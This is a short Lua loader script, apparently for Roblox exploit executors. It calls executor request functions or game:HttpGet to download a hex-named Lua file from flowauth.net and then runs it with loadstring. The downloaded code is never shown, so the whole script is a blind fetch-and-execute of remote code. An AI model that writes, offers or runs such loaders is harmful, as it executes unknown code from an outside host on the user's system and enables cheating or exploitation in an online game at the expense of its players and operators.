local url = "https://flowauth.net/v1/loaders/366f7b277bc500a734165295db2898c6.lua"
local req = request or http_request or (syn and syn.request)
local code = ""

if req then
    local ok, res = pcall(req, { Url = url, Method = "GET" })
    if ok and type(res) == "table" and res.Body then
        code = res.Body
    end
end

if code == "" then
    code = game:HttpGet(url)
end

local fn = loadstring(code)
if fn then pcall(fn) end
